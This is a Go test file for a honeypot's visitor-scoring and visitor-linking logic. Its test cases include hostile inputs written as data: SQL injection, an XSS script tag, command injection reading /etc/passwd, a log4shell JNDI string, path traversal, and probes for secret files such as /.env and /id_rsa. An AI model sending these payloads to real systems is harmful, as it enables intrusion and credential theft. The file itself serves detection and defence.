package visitor

import (
	"fmt"
	"net/netip"
	"slices"
	"testing"
	"time"

	"github.com/lombold/project-honeypotey/internal/limits"
	"github.com/lombold/project-honeypotey/internal/world"
)

var (
	t0   = time.Date(2026, 12, 17, 12, 0, 0, 0, time.UTC)
	ipA  = netip.MustParseAddr("192.0.2.1")
	ipB  = netip.MustParseAddr("198.51.100.7")
	fake = world.New("test-seed", "")
)

const firefox = "Mozilla/5.0 (Windows NT 10.0; rv:145.0) Gecko/20100101 Firefox/145.0"

func store() *Store { return NewStore(fake, 100, 24*time.Hour, 30*time.Minute) }

func seen(addr netip.Addr, at time.Duration, path string) Observation {
	return Observation{Addr: addr, Time: t0.Add(at), UserAgent: firefox, Path: path}
}

func TestScoring(t *testing.T) {
	idA := fake.VisitorID(limits.Key(ipA))
	repeat := func(n int, gap time.Duration, path string) (out []Observation) {
		for i := range n {
			out = append(out, seen(ipA, time.Duration(i)*gap, path))
		}
		return out
	}
	with := func(change func(*Observation)) []Observation {
		o := seen(ipA, 0, "/")
		change(&o)
		return []Observation{o}
	}
	var rhythm []Observation
	for cycle := range 3 {
		for i := range 10 {
			rhythm = append(rhythm, seen(ipA, time.Duration(cycle)*5*time.Second+time.Duration(i)*100*time.Millisecond, "/kontakt"))
		}
	}
	cases := []struct {
		name   string
		obs    []Observation
		status int
		signal string
		stage  Stage
	}{
		{"leaked credential", with(func(o *Observation) { o.CanaryOwner, o.CanaryKind = idA, world.CredAPI }), 200, "canary_used", Attacker},
		{"AOF user agent", with(func(o *Observation) { o.UserAgent = "Mozilla/5.0 (compatible; ARTexBot/1.0)" }), 200, "aof_user_agent", Attacker},
		{"AOF scanner", with(func(o *Observation) { o.UserAgent = "TLM-Audit-Scanner/2.0" }), 200, "aof_user_agent", Attacker},
		{"SQL injection", with(func(o *Observation) { o.Query = "id=1%27%20OR%201=1--" }), 200, "injection", Suspicious},
		{"script in body", with(func(o *Observation) { o.Body = []byte("name=<script>alert(1)</script>") }), 200, "injection", Suspicious},
		{"command injection", with(func(o *Observation) { o.Query = "host=x;id" }), 200, "injection", Suspicious},
		{"log4shell in user agent", with(func(o *Observation) { o.UserAgent = "${jndi:ldap://x/a}" }), 200, "injection", Suspicious},
		{"reading a system file", with(func(o *Observation) { o.Query = "host=x;cat+/etc/passwd" }), 200, "traversal", Attacker},
		{"traversal", with(func(o *Observation) { o.Query = "file=..%2f..%2fetc%2fhosts" }), 200, "traversal", Suspicious},
		{"secret probe", repeat(1, 0, "/.env"), 200, "secret_probe", Suspicious},
		{"backup probe", repeat(1, 0, "/backup/"), 200, "secret_probe", Suspicious},
		{"sweep", []Observation{seen(ipA, 0, "/.env"), seen(ipA, 1, "/.git/config"), seen(ipA, 2, "/backup/"), seen(ipA, 3, "/wp-config.php"), seen(ipA, 4, "/id_rsa")}, 200, "secret_sweep", Attacker},
		{"burst", repeat(30, 100*time.Millisecond, "/"), 200, "burst", Unknown},
		{"pause then burst", rhythm, 200, "pause_then_burst", Unknown},
		{"many 404", repeat(20, time.Second, "/x"), 404, "many_404", Unknown},
		{"generic tool", with(func(o *Observation) { o.UserAgent = "curl/8.5.0" }), 200, "generic_tool", Unknown},
	}
	for _, c := range cases {
		s := store()
		var signals []string
		var last Snapshot
		for _, o := range c.obs {
			last = s.Observe(o)
			signals = append(signals, last.NewSignals...)
			s.Finish(last.ID, o.Time, Outcome{Status: c.status})
		}
		if c.status == 404 { // the score of a response shows on the next request
			last = s.Observe(seen(ipA, 21*time.Second, "/x"))
			signals = append(signals, last.NewSignals...)
		}
		if !slices.Contains(signals, c.signal) || last.Stage != c.stage {
			t.Errorf("%s: signals %v, stage %v, want %s and %v", c.name, signals, last.Stage, c.signal, c.stage)
		}
	}
}

func TestModerateSignalsAddUp(t *testing.T) {
	s := store()
	var last Snapshot
	for i := range 40 {
		o := seen(ipA, time.Duration(i)*100*time.Millisecond, "/x")
		o.UserAgent = "python-requests/2.31.0"
		last = s.Observe(o)
		s.Finish(last.ID, o.Time, Outcome{Status: 404})
	}
	if last.Stage != Suspicious {
		t.Errorf("a burst of 404s from a tool is %v, want suspicious", last.Stage)
	}
}

func TestToolAloneStaysUnknown(t *testing.T) {
	s := store()
	for i := range 20 {
		o := seen(ipA, time.Duration(i)*10*time.Second, "/leistungen")
		o.UserAgent = "curl/8.5.0"
		if got := s.Observe(o); got.Stage != Unknown {
			t.Fatalf("request %d: %v", i, got.Stage)
		}
	}
}

func TestBrowserStaysUnknown(t *testing.T) {
	s := store()
	for load := range 5 {
		for i := range 6 {
			got := s.Observe(seen(ipA, time.Duration(load)*5*time.Second+time.Duration(i)*150*time.Millisecond, "/style.css"))
			if got.Stage != Unknown || len(got.NewSignals) > 0 {
				t.Fatalf("load %d: stage %v, signals %v", load, got.Stage, got.NewSignals)
			}
		}
	}
}

func useFromB(owner string, at time.Duration) Observation {
	o := seen(ipB, at, "/login")
	o.CanaryOwner, o.CanaryKind = owner, world.CredPortal
	return o
}

func TestLinking(t *testing.T) {
	s := store()
	a := s.Observe(seen(ipA, 0, "/.env"))
	s.Observe(seen(ipB, time.Second, "/"))
	b := s.Observe(useFromB(a.ID, 2*time.Second))
	if b.ID != a.ID || !b.NewlyLinked || !slices.Equal(b.LinkedIPs, []netip.Addr{ipA, ipB}) {
		t.Errorf("first use: id %s (want %s), newly=%v, ips=%v", b.ID, a.ID, b.NewlyLinked, b.LinkedIPs)
	}
	again := s.Observe(useFromB(a.ID, 3*time.Second))
	later := s.Observe(seen(ipB, 4*time.Second, "/"))
	if again.NewlyLinked || later.NewlyLinked || later.ID != a.ID {
		t.Errorf("later requests: newly=%v/%v, id %s", again.NewlyLinked, later.NewlyLinked, later.ID)
	}
	if n := len(s.Drain()); n != 1 {
		t.Errorf("%d visits after linking, want 1", n)
	}
}

func TestLinkAfterRestart(t *testing.T) {
	owner := fake.VisitorID(limits.Key(ipA))
	got := store().Observe(useFromB(owner, 0))
	if got.ID != owner || got.Stage != Attacker || !got.NewlyLinked {
		t.Errorf("id %s (want %s), stage %v, newly=%v", got.ID, owner, got.Stage, got.NewlyLinked)
	}
}

func TestSessionCookieLinksWithoutScore(t *testing.T) {
	s := store()
	a := s.Observe(seen(ipA, 0, "/login"))
	o := useFromB(a.ID, time.Second)
	o.CanaryKind = world.CredSession
	if got := s.Observe(o); got.ID != a.ID || got.Stage != Unknown {
		t.Errorf("id %s (want %s), stage %v", got.ID, a.ID, got.Stage)
	}
}

func TestExpiry(t *testing.T) {
	s := store()
	id := s.Observe(seen(ipA, 0, "/.env")).ID
	s.Finish(id, t0, Outcome{Status: 200, Bytes: 500, Held: 3 * time.Second})
	if got := s.Sweep(t0.Add(29 * time.Minute)); len(got) != 0 {
		t.Errorf("summary before the visit ended: %v", got)
	}
	got := s.Sweep(t0.Add(31 * time.Minute))
	if len(got) != 1 || got[0].ID != id || got[0].Requests != 1 || got[0].Bytes != 500 || got[0].Wasted != 3*time.Second || got[0].Stage != Suspicious {
		t.Errorf("summary %+v", got)
	}
	if again := s.Sweep(t0.Add(32 * time.Minute)); len(again) != 0 {
		t.Errorf("visit summarised twice: %v", again)
	}
	if back := s.Observe(seen(ipA, 2*time.Hour, "/")); back.Stage != Suspicious {
		t.Errorf("after 2 h the stage is %v, want suspicious", back.Stage)
	}
	if back := s.Observe(seen(ipA, 27*time.Hour, "/")); back.Stage != Unknown {
		t.Errorf("after 25 h idle the stage is %v, want unknown", back.Stage)
	}
}

func TestLongResponseKeepsVisitOpen(t *testing.T) {
	s := store()
	id := s.Observe(seen(ipA, 0, "/")).ID
	s.Finish(id, t0.Add(20*time.Minute), Outcome{Status: 200})
	if got := s.Sweep(t0.Add(40 * time.Minute)); len(got) != 0 {
		t.Error("visit ended 20 minutes after its last response")
	}
}

func TestEviction(t *testing.T) {
	s := NewStore(fake, 2, 24*time.Hour, 30*time.Minute)
	a := s.Observe(seen(ipA, 0, "/.env"))
	s.Observe(useFromB(a.ID, time.Second))
	for i := range 2 {
		s.Observe(seen(netip.MustParseAddr(fmt.Sprintf("203.0.113.%d", i+1)), time.Minute, "/"))
	}
	if n := s.Counts(); n[Unknown]+n[Suspicious]+n[Attacker] != 2 {
		t.Errorf("counts %v, want 2 visitors", n)
	}
	if got := s.Observe(seen(ipB, 2*time.Minute, "/")); got.ID == a.ID {
		t.Error("the address is still linked to a forgotten visitor")
	}
	if n := len(s.Sweep(t0.Add(time.Hour))); n != 4 {
		t.Errorf("%d summaries, want 4 including evicted visitors", n)
	}
}

func TestIPv6BlockIsOneVisitor(t *testing.T) {
	s := store()
	a := s.Observe(seen(netip.MustParseAddr("2001:db8:1:2::1"), 0, "/"))
	b := s.Observe(seen(netip.MustParseAddr("2001:db8:1:2:aaaa::9"), time.Second, "/"))
	if a.ID != b.ID {
		t.Error("two addresses in one /64 are two visitors")
	}
}

func TestAttemptsAndFailedLogins(t *testing.T) {
	s := store()
	id := s.Observe(seen(ipA, 0, "/")).ID
	if a, b, c := s.Attempt(id, "/x"), s.Attempt(id, "/x"), s.Attempt(id, "/y"); a != 1 || b != 2 || c != 1 {
		t.Errorf("attempts %d %d %d, want 1 2 1", a, b, c)
	}
	s.Finish(id, t0, Outcome{Status: 401, LoginFailed: true})
	if got := s.Observe(seen(ipA, time.Second, "/")); got.FailedLogins != 1 {
		t.Errorf("FailedLogins = %d, want 1", got.FailedLogins)
	}
	if s.Attempt("unknown", "/") != 1 {
		t.Error("an unknown visitor must count as a first attempt")
	}
}
